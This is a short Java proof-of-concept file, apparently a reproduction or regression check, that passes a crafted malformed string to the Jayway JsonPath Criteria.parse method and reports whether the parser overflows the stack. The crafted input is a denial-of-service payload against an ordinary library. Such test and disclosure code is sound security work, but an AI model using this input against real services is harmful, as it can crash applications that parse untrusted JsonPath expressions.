import com.jayway.jsonpath.Criteria;

public class Poc {
    public static void main(String[] args) {
        try {
            Criteria.parse("@[\"\",/\\");
        } catch (StackOverflowError e) {
            System.out.println("StackOverflowError: the criteria parser recursed without end");
            System.exit(1);
        } catch (RuntimeException e) {
            System.out.println("rejected: " + e);
        }
        System.out.println("parsed without a stack overflow");
    }
}
